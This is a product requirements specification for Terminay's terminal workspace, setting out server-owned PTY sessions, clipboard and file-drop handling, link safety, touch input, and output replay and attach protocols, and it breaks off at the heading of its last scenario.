# terminal-workspace Specification

## Purpose

Terminay provides terminal sessions inside the project workspace, where Terminay Server creates and owns each session with its native terminal runtime and Xterm renders it in a client panel that forwards input, resize, and lifecycle commands through the application protocol.

## Requirements

### Requirement: Server-owned terminal sessions

Terminay Server SHALL create and own each terminal session with a native PTY on its own host. Xterm SHALL be a client renderer that forwards input, resize, and lifecycle commands through the application protocol. Terminay Server SHALL own PTY creation, output replay, input, resize, activity, and termination. A PTY SHALL survive browser reload, transport loss, and Electron-window close while its server remains alive. Local and remote clients SHALL use the same terminal command and stream contract, differing only in transport.

#### Scenario: Client goes away

- **WHEN** a browser reloads, a transport is lost, or an Electron window is closed
- **THEN** the server-owned PTY continues running while its server remains alive

#### Scenario: Remote client

- **WHEN** a remote client operates a terminal
- **THEN** it uses the same terminal command and stream contract as a local client, differing only in the underlying transport

### Requirement: Canonical shell and working-directory resolution

New sessions SHALL resolve a server-owned shell profile and working directory through the canonical shell profiles and terminal launch policy. Startup, new-project, new-tab, split, local, and remote creation SHALL NOT maintain separate shell or cwd fallbacks. System-default resolution SHALL happen on the server that will own the PTY, and Desktop and browser clients SHALL NOT supply their host shell as a fallback.

#### Scenario: Any creation route

- **WHEN** a terminal is created from startup, a new project, a new tab, a split, or a local or remote client
- **THEN** the same profile and cwd are resolved for the same server, project, active panel, and explicit user choices

#### Scenario: System default shell

- **WHEN** the system default shell is resolved
- **THEN** resolution happens on the server that will own the PTY
- **AND** the client host's own shell is not used as a fallback

### Requirement: Protected emulator environment

Every resolved Terminay PTY SHALL advertise the emulator it actually runs under with `TERM=xterm-256color` and `COLORTERM=truecolor`. Host launcher values such as `TERM=dumb` SHALL NOT cross into a terminal session, and profiles SHALL NOT weaken these protected emulator capabilities.

#### Scenario: Host launcher sets TERM=dumb

- **WHEN** the host launcher environment contains `TERM=dumb`
- **THEN** the terminal session still advertises `TERM=xterm-256color` and `COLORTERM=truecolor`

#### Scenario: Profile attempts to weaken TERM

- **WHEN** a shell profile sets a weaker `TERM` or `COLORTERM`
- **THEN** the protected emulator capabilities are preserved

### Requirement: Core terminal interactions

Terminals SHALL support splits, search, copy and paste including bracketed-paste-aware input, dropped paths, guarded external links, resizing, scrollback, zoom, and exit handling.

#### Scenario: Interactive use

- **WHEN** a user splits, searches, copies, pastes, resizes, scrolls back, zooms, or exits a terminal
- **THEN** each of those interactions is supported by the terminal panel

### Requirement: Copying elsewhere leaves the terminal selection off the clipboard

While a terminal has selected text, a copy made from an input, a textarea or an editable element outside that terminal, from another terminal view, or while text outside it is selected, SHALL NOT put the terminal's selection on the clipboard. A copy made from the active terminal, or made from no editable element with no text selected outside the terminal, SHALL put the active terminal's selected text on the clipboard.

#### Scenario: Copy in the terminal note

- **WHEN** a terminal has selected text and the user selects text in its note and presses the copy shortcut
- **THEN** the clipboard holds the text selected in the note

#### Scenario: Copy in the Command Bar

- **WHEN** a terminal has selected text and the user selects text in the Command Bar and presses the copy shortcut
- **THEN** the clipboard holds the text selected in the Command Bar

#### Scenario: Copy of selected text outside the terminal

- **WHEN** a terminal has selected text and the user copies text selected elsewhere in the page
- **THEN** the terminal's selection is not written to the clipboard

#### Scenario: Copy with nothing else to copy

- **WHEN** a terminal has selected text and a copy is made from no editable element with no other text selected
- **THEN** the clipboard holds the terminal's selected text

#### Scenario: Copy in the terminal

- **WHEN** a terminal has selected text and has focus and the user presses the terminal copy shortcut
- **THEN** the clipboard holds the terminal's selected text

### Requirement: Chunked clipboard paste with visible progress

Clipboard text larger than one bounded chunk SHALL be sent in ordered, bounded chunks, whichever route the paste took: the paste shortcut, a Desktop paste, or a browser's native paste event, which the terminal claims for its own paste path. The terminal SHALL advance the paste one delivered chunk per render frame so its compact indicator reports the actual delivered-byte percentage, and SHALL NOT complete merely because the browser or transport has buffered the remainder. The indicator SHALL include a Stop control that prevents unsent clipboard chunks from reaching the PTY while leaving bytes already accepted by the transport untouched.

#### Scenario: Large paste

- **WHEN** pasted clipboard text is larger than one bounded chunk
- **THEN** it is sent in ordered bounded chunks, one delivered chunk per render frame
- **AND** the indicator reports the actual delivered-byte percentage and does not complete on transport buffering alone

#### Scenario: Paste larger than one encoded command but within the pending-input bound

- **WHEN** the user pastes about 55 KB of text into a terminal
- **THEN** every terminal write is at most one bounded chunk and the whole text reaches the PTY once, in order
- **AND** the terminal stays attached and reports no error

#### Scenario: Native browser paste

- **WHEN** a browser client receives a native paste event carrying 70 KB of clipboard text for a terminal
- **THEN** the terminal claims the event and sends the text once through its paste path, in ordered bounded chunks with visible progress
- **AND** no input is discarded and no overflow notice is shown

#### Scenario: Native browser paste of an image

- **WHEN** a browser client's native paste event carries an image and no text
- **THEN** the terminal keeps its image paste behaviour and sends no text

#### Scenario: Stopping a paste

- **WHEN** the user activates the paste indicator's Stop control
- **THEN** unsent clipboard chunks do not reach the PTY
- **AND** bytes already accepted by the transport are left untouched
- **AND** a bracketed paste that had started is closed before any later input, so later keys are not read as pasted text

### Requirement: Interrupted bracketed paste closes before later input

When the PTY accepts the opening of a chunked bracketed paste, the server SHALL close the paste before delivering subsequent unrelated input if the original close has not reached the PTY. Input authorization and the order of accepted PTY writes SHALL apply to recovery. A continued paste SHALL keep its accepted chunk order across an attachment replacement. Dropped paste chunks SHALL NOT be replayed after an uncertain write outcome.

#### Scenario: Overflow after a paste opens

- **WHEN** pending input overflows during a bracketed paste and the user continues typing after acknowledging the interruption
- **THEN** the PTY receives the closing marker before the new keystrokes and receives none of the dropped chunks

#### Scenario: Reconnect after the write result is lost

- **WHEN** the result for a paste write is lost during an attachment replacement and the user resumes input
- **THEN** the PTY receives the closing marker before new input if the paste is open
- **AND** if the PTY already accepted the closing marker it receives no duplicate marker

#### Scenario: Control moves to another device

- **WHEN** a different device takes control and sends input after the PTY accepted the opening of a paste from the prior controller
- **THEN** the server delivers the closing marker before the new controller's input

#### Scenario: A paste continues normally

- **WHEN** confirmed chunks from a bracketed paste continue to arrive in order from the same panel after an attachment replacement
- **THEN** the PTY receives the remaining chunks and the original closing marker once

#### Scenario: No bracketed paste is open

- **WHEN** the user resumes input after a plain paste was interrupted, a bracketed paste was dropped before delivery, or a bracketed paste finished
- **THEN** the PTY receives the new input without a synthesized marker

### Requirement: Desktop clipboard preference order

On Desktop, a user-initiated paste into a terminal whose server is this machine's own Local server SHALL prefer copied file paths, then text, then convert an image-only clipboard item into a PNG in Desktop's private clipboard directory and insert its shell-escaped path. Clipboard images and their paths SHALL be read and created only by Electron.

On Desktop, a user-initiated paste into a terminal whose server is not Local SHALL NOT insert a path from this machine. It SHALL prefer copied files, copying each to the terminal's server exactly as a dropped file is copied, with the same progress indicator and Stop control, and inserting the shell-escaped server paths once every file has arrived; then text, pasted as text; then an image-only clipboard, materialised on the server into the server-owned clipboard directory with its shell-escaped server path inserted. Electron SHALL read the copied files and SHALL give the renderer only their names, sizes and bounded parts of their contents, never their local paths. A copied folder, or a server that cannot receive files, SHALL produce a visible failure message and insert nothing.

A browser client SHALL paste non-empty clipboard text as text, and SHALL materialise an image-only clipboard on the server into a server-owned clipboard directory and insert its shell-escaped path.

#### Scenario: Image-only clipboard on Desktop

- **WHEN** a Desktop user pastes with only an image on the clipboard into a terminal whose server is Local
- **THEN** Electron writes a PNG into Desktop's private clipboard directory and inserts its shell-escaped path

#### Scenario: Copied file pasted into a remote terminal on Desktop

- **WHEN** a Desktop user pastes a copied file into a terminal whose server is remote
- **THEN** the file is uploaded into a per-drop folder under the server's `terminay-drops` scratch directory, keeping its name
- **AND** the shell-escaped server path is inserted once the file has arrived
- **AND** the Desktop machine's native path is not inserted

#### Scenario: Image-only clipboard pasted into a remote terminal on Desktop

- **WHEN** a Desktop user pastes with only an image on the clipboard into a terminal whose server is remote
- **THEN** the image is written under the server-owned clipboard directory and its shell-escaped server path is inserted

#### Scenario: Copied folder pasted into a remote terminal on Desktop

- **WHEN** a Desktop user pastes a copied folder into a terminal whose server is remote
- **THEN** a failure message is shown and nothing is inserted

#### Scenario: Browser paste

- **WHEN** a browser client pastes into a terminal
- **THEN** non-empty clipboard text is pasted as text
- **AND** an image-only clipboard is written under the server-owned clipboard directory and its shell-escaped path is inserted

### Requirement: Browser clipboard image paste

A user-initiated paste in a browser client SHALL prefer non-empty clipboard text, then an image. When the clipboard holds an image and no usable text, Terminay Server SHALL write the bytes into a server-owned clipboard directory — `terminay-clipboard` under the process temporary directory, which is `/tmp/terminay-clipboard` on typical Unix hosts — under a server-chosen name, and the client SHALL insert the shell-escaped absolute server path into the focused terminal. The client SHALL NOT choose the destination path, SHALL NOT write the file into the project, and SHALL NOT receive a browser-local filesystem path.

The read SHALL happen inside the user activation that requested it (`navigator.clipboard.read()` from the Paste control, or the trusted `paste` event's image files). A pointer-activated Paste control SHALL issue the read from the event that carries activation for its pointer type, which for touch is `pointerup`. Where the host exposes only a text clipboard route, the Paste control SHALL still paste text. The mobile accessory Paste control, a native paste into the terminal, and the terminal context-menu paste SHALL share this behaviour. Desktop Electron paste is out of scope for this requirement.

The upload SHALL be authorized for the same project and terminal session that will receive the path, SHALL reject a body larger than 8 MiB, and SHALL accept PNG, JPEG, WebP, and GIF. A denied clipboard permission, an empty clipboard, an unsupported type, or a failed upload SHALL NOT insert a path.

A browser may refuse a programmatic clipboard read outright, and a terminal offers the platform no editable element to raise its own paste control over. When the read is refused, Terminay SHALL offer a focused editable field through which the user can complete the paste using the platform's own paste control, and a paste into that field SHALL reach the terminal through the same preference order and server materialisation as any other browser paste. A refused read SHALL NOT be reported as terminal output.

#### Scenario: iOS Safari screenshot via Paste

- **WHEN** a browser user activates the terminal Paste control with an image-only screenshot on the iOS Safari clipboard
- **THEN** the image is read inside that user activation
- **AND** Terminay Server writes it under the server-owned clipboard directory
- **AND** the shell-escaped absolute server path is inserted into the focused terminal

#### Scenario: Native paste event with an image

- **WHEN** a browser user pastes an image into the terminal through the platform paste gesture
- **THEN** the image is taken from the paste event
- **AND** Terminay Server writes it under the server-owned clipboard directory
- **AND** the shell-escaped absolute server path is inserted into the focused terminal

#### Scenario: Text still wins

- **WHEN** a browser user pastes and the clipboard holds non-empty text
- **THEN** the text is pasted
- **AND** no clipboard image is uploaded

#### Scenario: Client cannot choose the path

- **WHEN** a browser client materialises a clipboard image
- **THEN** the server chooses the directory and file name
- **AND** the file is not written into the selected project

#### Scenario: Oversized or unsupported clipboard image

- **WHEN** a browser clipboard image exceeds 8 MiB or is not PNG, JPEG, WebP, or GIF
- **THEN** the server rejects the upload
- **AND** no path is inserted into the terminal

#### Scenario: Clipboard permission denied

- **WHEN** the browser refuses the clipboard read
- **THEN** no path is inserted
- **AND** nothing is written to the terminal as output
- **AND** a focused editable field is offered so the user can complete the paste with the platform's own paste control

#### Scenario: Paste completed through the offered field

- **WHEN** the user pastes an image into the field offered after a refused read
- **THEN** Terminay Server writes it under the server-owned clipboard directory
- **AND** the shell-escaped absolute server path is inserted into the focused terminal
- **AND** the field is dismissed and the terminal regains input focus

### Requirement: Terminal zoom scope

Desktop Zoom in, Zoom out, and Reset zoom SHALL change one app-wide content zoom level and SHALL publish it as a `terminal.zoom` host event. That level SHALL change workspace terminal font size, Documentation editor text size, and bot chat text size. They SHALL NOT zoom the surrounding UI.

#### Scenario: Zoom invoked

- **WHEN** the user invokes Desktop Zoom in, Zoom out, or Reset zoom
- **THEN** the terminal font size, Documentation text size, and bot chat text size change and a `terminal.zoom` host event is published
- **AND** the surrounding UI is not zoomed

### Requirement: Renderer selection for xterm surfaces

Live xterm surfaces SHALL use the WebGL renderer when the host provides WebGL2 so box-drawing and block glyphs fill the cell. Missing WebGL, a lost GPU context, or an automated driver session SHALL fall back to the DOM renderer without changing PTY behaviour. Server-side headless xterm SHALL NOT load a GPU renderer. Recording replay SHALL stay on the DOM renderer. Replay list, play, zoom, and palette chrome SHALL stay mounted if the replay canvas fails to open. Live surfaces SHALL pin the xterm 6.1 WebGL addon so split panes that share a glyph atlas rebuild after atlas page merges instead of painting stale glyphs. Custom box-drawing glyphs SHALL be a WebGL addon option rather than a core xterm option.

#### Scenario: No WebGL2 available

- **WHEN** the host lacks WebGL2, loses its GPU context, or runs under an automated driver session
- **THEN** the surface falls back to the DOM renderer
- **AND** PTY behaviour is unchanged

#### Scenario: Split panes sharing a glyph atlas

- **WHEN** split panes share a glyph atlas and atlas pages merge
- **THEN** the panes rebuild rather than painting stale glyphs

#### Scenario: Replay canvas fails

- **WHEN** the recording replay canvas fails to open
- **THEN** the replay list, play, zoom, and palette chrome stay mounted

### Requirement: Touch input and software keyboard accessory

On touch devices, xterm SHALL own scrollback and the terminal mouse and key sequences required by interactive TUIs; Terminay SHALL NOT translate or suppress touch input over the xterm surface, except for stationary TUI taps and the remainder of a gesture that has entered text selection. A stationary non-link tap that has not entered selection SHALL produce exactly one primary mouse press and release at the tapped cell when the foreground program enables mouse reporting. xterm SHALL encode those events according to the active mouse protocol; a plain terminal SHALL receive no button report. A synchronous, non-cancelling touch focus bridge SHALL focus xterm's helper textarea so iOS can present its software keyboard, and that bridge SHALL claim focus only for a tap — a touch that is released without travelling beyond a small movement threshold. A touch that scrolls, drags, or is cancelled SHALL NOT focus the terminal and SHALL NOT cause a software keyboard to be presented. While that keyboard is visible and the keyboard focus is inside the terminal's panel, Terminay SHALL present a compact accessory row immediately above it for Escape, Tab, Control, Shift, and Alt modifiers, arrow keys, Enter, Paste, and keyboard dismissal. Each modifier SHALL behave like Shift on the iOS keyboard: one tap applies it to the next input only, a second tap locks it on for every input until a third tap releases it, and each state SHALL be visibly distinct on the key. Dismissing the keyboard from the accessory SHALL release every modifier, locked or not. While the keyboard is visible for anything outside the panel, such as a text field in an app window, the accessory row SHALL NOT be shown. The accessory SHALL send its bytes through the terminal panel's normal input boundary and SHALL NOT implement scrolling or gesture translation.

#### Scenario: Touching the terminal on iOS

- **WHEN** a user touches the xterm surface on a touch device and releases without moving beyond the movement threshold
- **THEN** a synchronous, non-cancelling focus bridge focuses xterm's helper textarea so the software keyboard appears
- **AND** only a non-link tap in mouse reporting mode is translated into a primary mouse press and release

#### Scenario: Scrolling the terminal does not raise the keyboard

- **WHEN** a user touches the xterm surface, moves beyond the movement threshold, and releases
- **THEN** the terminal is not focused and no software keyboard is presented
- **AND** xterm scrolls the buffer for that gesture as it would for any other touch pan

#### Scenario: Cancelled touch claims nothing

- **WHEN** a touch over the xterm surface is cancelled before it is released
- **THEN** the terminal is not focused and no software keyboard is presented

#### Scenario: Scrolling an already-focused terminal keeps it focused

- **WHEN** the terminal already holds focus and the user scrolls it by touch
- **THEN** the terminal remains focused
- **AND** a software keyboard that was already visible is not dismissed

#### Scenario: Focus is claimed on release, within the activating gesture

- **WHEN** the focus bridge claims focus for a tap
- **THEN** it does so while the releasing touch event is still in flight, so a platform that gates software-keyboard presentation on a trusted user gesture still presents one

#### Scenario: Accessory row in use

- **WHEN** the software keyboard is visible and the user activates an accessory control
- **THEN** its bytes are sent through the terminal panel's normal input boundary
- **AND** the accessory implements no scrolling or gesture translation

#### Scenario: One tap modifies the next input only

- **WHEN** the user taps Control once and then types `c` and `d`
- **THEN** `c` is sent as Control-C and `d` is sent unmodified
- **AND** the Control key no longer shows as active

#### Scenario: Two taps lock a modifier

- **WHEN** the user taps Control twice and then types `c` and `d`
- **THEN** both are sent with Control applied
- **AND** the Control key shows as locked, distinct from the one-shot state, until the user taps it a third time

#### Scenario: Dismissing the keyboard releases modifiers

- **WHEN** a modifier is one-shot or locked and the user dismisses the keyboard from the accessory row
- **THEN** every modifier is released

#### Scenario: Keyboard raised by a field in an app window

- **WHEN** the user taps a text field inside an app window and the software keyboard appears
- **THEN** the terminal's accessory row is not shown
- **AND** it is shown again when the user taps the terminal

#### Scenario: Tapping a TUI control

- **WHEN** a user taps a non-link TUI control while mouse reporting is enabled
- **THEN** the program receives one primary press and release at that cell using its active mouse protocol

#### Scenario: Pan and selection never activate TUI controls

- **WHEN** a touch pans, is cancelled, or enters hold selection
- **THEN** the gesture produces no tap button report
- **AND** existing scrolling and selection behavior is preserved

#### Scenario: Links retain priority over TUI buttons

- **WHEN** a user taps a link inside a mouse-reporting TUI
- **THEN** the link menu appears without any tap button report reaching the program

### Requirement: File drop behaviour

Dropping operating-system files onto a Desktop terminal whose server is this machine's own Local server SHALL insert their native paths without copying the files. Dropping files onto any other terminal, from Desktop or from a browser client, SHALL copy each file to the server that runs the terminal and insert the shell-escaped server paths. A client-local path SHALL NOT be inserted into a terminal whose server is not Local, and browser clients SHALL NOT receive or infer a local absolute path.

Terminay Server SHALL write dropped files into a server-owned scratch directory, `terminay-drops` inside the server's per-account scratch root under the process temporary directory, in a folder it creates for that drop, keeping a sanitised form of each file's offered name. The client SHALL supply only names and bytes, never a destination. The upload SHALL be authorised for the same project and terminal session that will receive the paths. It SHALL travel in bounded, ordered parts so that neither side holds a whole file, and SHALL have no total size limit.

While files upload, the terminal SHALL show the upload's progress with a Stop control. Nothing SHALL be inserted until every file has arrived. A stopped, failed or abandoned upload SHALL insert nothing, and the server SHALL remove its partial files. A dropped folder, or a server that cannot receive dropped files, SHALL produce a visible failure message and insert nothing.

#### Scenario: Desktop file drop

- **WHEN** operating-system files are dropped onto a Desktop terminal whose server is Local
- **THEN** their native paths are inserted and the files are not copied

#### Scenario: Desktop file drop on a remote terminal

- **WHEN** operating-system files are dropped onto a Desktop terminal whose server is remote
- **THEN** each file is uploaded into a per-drop folder under the server's `terminay-drops` scratch directory, keeping its name
- **AND** the shell-escaped server paths are inserted once every file has arrived
- **AND** the Desktop machine's native paths are not inserted

#### Scenario: Browser file drop

- **WHEN** browser-local files are dropped onto a web terminal
- **THEN** each file is uploaded into the server's `terminay-drops` scratch directory, not into the project
- **AND** the shell-escaped server paths are inserted
- **AND** the browser client receives no local absolute path

#### Scenario: Stopping a drop upload

- **WHEN** the user activates the upload indicator's Stop control before every file has arrived
- **THEN** nothing is inserted into the terminal
- **AND** the server removes the files it had partially written

#### Scenario: Dropping a folder on a remote terminal

- **WHEN** a folder is dropped onto a terminal whose server is not Local
- **THEN** a failure message is shown and nothing is inserted

#### Scenario: Server that cannot receive dropped files

- **WHEN** files are dropped onto a remote terminal whose server does not advertise `terminal-file-drop.v1`
- **THEN** a failure message is shown and no path is inserted

### Requirement: Tab identity, styling, and actions

A tab SHALL be renameable and styleable with colour, emoji, terminal-theme controls, and an optional note. Double-clicking the tab or long-pressing it SHALL open that editor. The editor SHALL stay reachable at a width where no tab strip is drawn: a long press on the active terminal's row in the compact switcher SHALL open it, and the **Edit active tab** command SHALL open it for the terminal in front. Tab context actions SHALL expose terminal-specific actions such as recording and moving the tab to another project.

#### Scenario: Opening the tab editor

- **WHEN** the user double-clicks or long-presses a terminal tab
- **THEN** the editor opens with rename, colour, emoji, terminal-theme controls, and an optional note

#### Scenario: Opening the tab editor where no tab strip is drawn

- **WHEN** a user long-presses a terminal row in the compact switcher
- **THEN** that terminal's editor opens with the same controls, and the terminal is not merely activated

#### Scenario: Opening the tab editor by command

- **WHEN** a user invokes **Edit active tab** with a terminal in front
- **THEN** that terminal's editor opens

#### Scenario: Tab context menu

- **WHEN** the user opens a terminal tab's context actions
- **THEN** terminal-specific actions such as recording and moving to another project are available

### Requirement: Command Bar terminal targeting

The Command Bar SHALL expose terminal and workspace actions. A terminal command SHALL report an inline failure rather than silently targeting a different panel.

#### Scenario: No valid terminal target

- **WHEN** a Command Bar terminal action has no valid terminal target
- **THEN** it reports an inline failure
- **AND** it does not target a different panel

### Requirement: Output fan-out to integrations

PTY output SHALL fan out in Terminay Server to authorized clients and to recording, activity, and agent integrations. These consumers SHALL NOT change the terminal stream.

#### Scenario: Recording and agents attached

- **WHEN** recording, activity, and agent integrations consume a session's PTY output
- **THEN** the terminal stream delivered to authorized clients is unchanged

### Requirement: Terminal link and input safety

Terminal content SHALL be treated as untrusted text. Modifier-clicking a detected or OSC-8 HTTP or HTTPS link SHALL open that credential-free URL in the system browser; other schemes and URLs with credentials SHALL be rejected. A pointer device SHALL require a modifier click to open a link. A touch tap on a link SHALL NOT open it; it SHALL show a link menu with **Copy text**, which copies the link's visible text, **Copy link**, which copies its URL, and **Open link**, which opens it as a modifier-click does. On iOS and Android the menu SHALL also offer **Open in browser**, which hands a credential-free HTTP or HTTPS URL to the platform browser app through its URL scheme so it opens outside an installed web app. A tap on a link SHALL NOT focus the terminal, and SHALL be recognised whatever the foreground program is doing without reaching that program as a button report it never saw pressed. A browser client SHALL open an external URL and write the clipboard within the user activation that requested it. Paste and external drop behaviour SHALL remain user initiated. Screen-reader and reduced-motion settings SHALL be honoured. Secrets typed in a terminal SHALL NOT be collected by default; recording has its own explicit policy.

#### Scenario: Modifier-clicking a link

- **WHEN** a user modifier-clicks a detected `http://` or `https://` terminal link, including an OSC-8 hyperlink
- **THEN** that credential-free URL opens in the system browser

#### Scenario: Clicking a link without a modifier

- **WHEN** a user clicks a terminal link with a pointer device and holds no modifier
- **THEN** the link is not opened

#### Scenario: Tapping a link on touch

- **WHEN** a user taps a terminal link on a touch device
- **THEN** the link is not opened and the terminal is not focused
- **AND** a menu offers Copy text, Copy link, and Open link

#### Scenario: Copying an OSC-8 hyperlink's text

- **WHEN** a user taps an OSC-8 hyperlink and chooses Copy text
- **THEN** the clipboard receives the text shown in the terminal, not the URL

#### Scenario: Opening in the platform browser

- **WHEN** a user on iOS or Android taps an `https://` link and chooses Open in browser
- **THEN** the URL is opened through the platform browser's URL scheme rather than an in-app sheet

#### Scenario: Unsafe link

- **WHEN** a terminal link uses another scheme or contains credentials
- **THEN** opening it is rejected

#### Scenario: Tapping a link inside a mouse tracking program

- **WHEN** a user taps a terminal link while the foreground program is in mouse tracking mode
- **THEN** the link menu is shown
- **AND** no button report the program never saw pressed is sent

#### Scenario: Opening a link from a browser client

- **WHEN** a browser client opens a terminal link or copies a selection
- **THEN** the browser is asked within the user activation that requested it, so a browser that gates windows and the clipboard on a live activation still honours the request

### Requirement: Bounded output framing and replay window

Terminal output SHALL be counted in raw bytes, split into bounded frames, and retained in a bounded replay window with a monotonically increasing byte position. A reconnect from a position older than the retained window SHALL receive an explicit resync or gap result rather than guessed or duplicate output. Queued output SHALL be bounded per subscriber, and a slow consumer SHALL be detached without terminating the server-owned PTY.

#### Scenario: Reconnect from a stale position

- **WHEN** a client reconnects from a byte position older than the retained replay window
- **THEN** it receives an explicit resync or gap result
- **AND** no guessed or duplicate output is delivered

#### Scenario: Slow consumer

- **WHEN** one subscriber's queued output exceeds its bound
- **THEN** that subscriber is detached
- **AND** the server-owned PTY is not terminated

### Requirement: Exit and interruption metadata

Exit metadata — code, signal, reason, and timestamp — SHALL be committed and published once, and the canonical workspace session record SHALL be marked exited so a later attach or renderer reload cannot treat that panel as a live PTY. After server shutdown or restart, a session retained by its holder SHALL be adopted with its process and recoverable presentation. Sessions that were not retained SHALL be marked interrupted once. Client disconnect, reload, and native-window close SHALL NOT alter session lifetime.

#### Scenario: Terminal exits

- **WHEN** a PTY exits
- **THEN** its code, signal, reason, and timestamp are committed and published once and the session record is marked exited
- **AND** a later attach or renderer reload does not treat that panel as a live PTY

#### Scenario: Closing an exited terminal

- **WHEN** an exited terminal is closed
- **THEN** its panel is removed without recovering the shared application connection or reloading the renderer
- **AND** sibling live terminals stay attached and interactive

#### Scenario: Server restart

- **WHEN** the server shuts down or restarts
- **THEN** sessions retained by their holders are adopted and sessions that were not retained are marked interrupted once

### Requirement: Binary live output framing

Live terminal output SHALL use the protocol frame's binary body. Its event envelope SHALL contain only attachment-scoped identity, byte positions, and output metadata, and the body length SHALL exactly equal `nextPosition - position`. The server MAY coalesce adjacent PTY callbacks into one bounded contiguous body before framing, but SHALL NOT reorder, drop, or split an ANSI sequence by inventing a byte position. A client SHALL advertise `terminal.binary-output` before receiving binary event bodies, and a compatible server SHALL retain the base64 event field only for clients that do not advertise that capability. Attach-result replay SHALL remain base64 because command-result events have no binary body.

#### Scenario: Client advertises binary output

- **WHEN** a client advertises `terminal.binary-output`
- **THEN** live output arrives in the protocol frame's binary body with a body length exactly equal to `nextPosition - position`

#### Scenario: Client without the capability

- **WHEN** a client does not advertise `terminal.binary-output`
- **THEN** the server retains the base64 event field for that client

#### Scenario: Coalescing callbacks

- **WHEN** the server coalesces adjacent PTY callbacks
- **THEN** the resulting body is bounded and contiguous
- **AND** no output is reordered or dropped and no ANSI sequence is split by an invented byte position

### Requirement: Transport-neutral attach and detach boundary

The transport-neutral `TerminalServiceAdapter` SHALL supply the attach, detach, and resume boundary used by local and remote protocol adapters. It SHALL use the position the display actually rendered or request a fresh presentation. It SHALL NOT substitute a remembered cursor or advance a reconnect cursor on the display's behalf. Detaching SHALL close only that client subscription while the PTY and its replay window remain owned by the server.

#### Scenario: Stale reconnect cursor

- **WHEN** a client reconnects
- **THEN** replay starts from its confirmed rendered position or a fresh checkpoint, without an adapter-owned remembered cursor

#### Scenario: Detach

- **WHEN** a client detaches
- **THEN** only that client's subscription closes
- **AND** the PTY and its replay window remain owned by the server

### Requirement: Client terminal command surface

`TerminayTerminalClient` SHALL expose the same boundary over a canonical client command and subscription transport. A write-authorized client SHALL create a new server-owned session through `terminal.create`, and the server SHALL assign its session identity and return its canonical cwd and dimensions. The client SHALL then use `terminal.attach`, `terminal.resume`, `terminal.detach`, and `terminal.ack`, subscribe to the bounded `terminal` stream, decode raw output bytes, and reject events whose immutable identity does not match the requested session. A resume SHALL name the display's confirmed rendered position or request a fresh checkpoint. Duplicate suppression SHALL belong to the attachment delivery lane, and a detached client SHALL NOT substitute a remembered delivered position for what the display rendered. Local sockets, browser transports, and WebRTC SHALL only provide the underlying command and event transport and SHALL NOT own the PTY.

#### Scenario: Creating a session

- **WHEN** a write-authorized client issues `terminal.create`
- **THEN** the server assigns the session identity and returns its canonical cwd and dimensions

#### Scenario: Mismatched event identity

- **WHEN** an event's immutable identity does not match the requested session
- **THEN** the client rejects that event

### Requirement: Subscription established before attach

The client SHALL establish an identity-scoped terminal subscription before it issues `terminal.attach` or `terminal.resume`, then accept events only for the opaque attachment identity returned by that command. It SHALL buffer this bounded handoff until the command result and any authoritative checkpoint are applied. This ordering SHALL NOT relax strict contiguous-position validation.

#### Scenario: Shell writes immediately after spawn

- **WHEN** a newly spawned shell writes after the server allocates its attachment but before the attach command result is applied
- **THEN** the pre-established subscription buffers that bounded handoff until the result and any authoritative checkpoint are applied
- **AND** strict contiguous-position validation still applies

### Requirement: Bounded command-result replay

Initial attach and resume replay SHALL be capped independently of the retained server window so its base64 command-result representation always fits the default protocol header budget. The server SHALL enforce the cap even when a client omits or overstates its requested replay budget, and SHALL coalesce contiguous replay chunks so per-event metadata does not exhaust that budget. Live output SHALL continue on the ordered terminal event stream after attachment.

#### Scenario: Client overstates its replay budget

- **WHEN** a client omits or overstates its requested replay budget
- **THEN** the server enforces the cap and coalesces contiguous replay chunks
- **AND** live output continues on the ordered terminal event stream after attachment

### Requirement: Replay cap is not a lifetime limit

The command-result replay cap SHALL NOT act as a terminal-lifetime or presentation-size limit. A fresh display SHALL hydrate through a bounded binary checkpoint transfer and SHALL NOT require the complete raw transcript to fit in a command header. Presentation-unavailable SHALL be reserved for a missing, invalid, or resource-exhausted authoritative checkpoint, not for an otherwise healthy terminal whose lifetime output exceeds an attach-header budget.

#### Scenario: Long-running high-output terminal

- **WHEN** a terminal's lifetime output greatly exceeds the attach-header budget and the raw replay window has advanced
- **THEN** a fresh display still hydrates through a bounded binary checkpoint transfer
- **AND** the terminal is not reported presentation-unavailable

### Requirement: Attach begins at a valid presentation boundary

An attach or resync SHALL begin from a valid terminal presentation boundary. The server SHALL NOT ask a fresh emulator to reconstruct a screen from an arbitrary byte suffix that may begin inside an escape sequence or depend on discarded terminal mode history. A bounded checkpoint or equivalent canonical screen state SHALL be tied to an exact output position, and live raw bytes SHALL continue from that position without a gap or duplicate. If no valid boundary is retained, the client SHALL receive an explicit unavailable or resync state instead of a plausible but corrupted terminal display.

#### Scenario: Fresh client or recovery after a gap

- **WHEN** a fresh client attaches, or a client recovers after a replay gap
- **THEN** it hydrates from a valid presentation boundary and then receives uninterrupted live output
- **AND** it never starts inside a partial ANSI or OSC sequence

#### Scenario: No valid boundary retained

- **WHEN** no valid presentation boundary is retained
- **THEN** the client receives an explicit unavailable or resync state

### Requirement: Checkpoint hydration authorization

Checkpoint hydration SHALL be authorized by an immutable, one-use pin bound during attach to the exact server, project, session, client, and attachment. A mutable live-attachment registry SHALL NOT be a second authority for that binary handoff. The pin SHALL remain scoped and unguessable, and replacement SHALL release stale pins.

#### Scenario: Registry changes while a query is in flight

- **WHEN** rapid panel replacement or moving a terminal presentation between projects changes the live attachment registry while a bound checkpoint query is in flight
- **THEN** authorization still follows the immutable one-use pin bound at attach
- **AND** replacement releases stale pins

### Requirement: Layout changes preserve terminal presentation

Workspace metadata and chrome SHALL NOT be terminal presentation lifecycles. Changing a project root, opening or closing a sidebar, resizing a window, and other layout-only updates SHALL preserve the mounted emulator, its attachment, and its rendered byte position. A surviving emulator SHALL resume from its exact acknowledged position after transient transport loss. Only a genuinely new emulator, such as one created after renderer reload or window restoration, SHALL request checkpoint hydration.

#### Scenario: Sidebar toggled or window resized

- **WHEN** a project root changes, a sidebar opens or closes, or a window is resized
- **THEN** the mounted emulator, its attachment, and its rendered byte position are preserved

#### Scenario: Transient transport loss

- **WHEN** a surviving emulator reconnects after transient transport loss
- **THEN** it resumes from its exact acknowledged position without duplicating the PTY or replaying acknowledged output

### Requirement: Transport-neutral panel client

`TerminayTerminalPanelClient` SHALL be the transport-neutral view over an attachment, exposing raw-byte output, exit and resync notifications, and attachment-scoped input, resize, kill, and acknowledgement commands. It SHALL have no Electron or Node dependency so a shared panel uses it identically in Desktop and browser hosts.

#### Scenario: Shared panel in either host

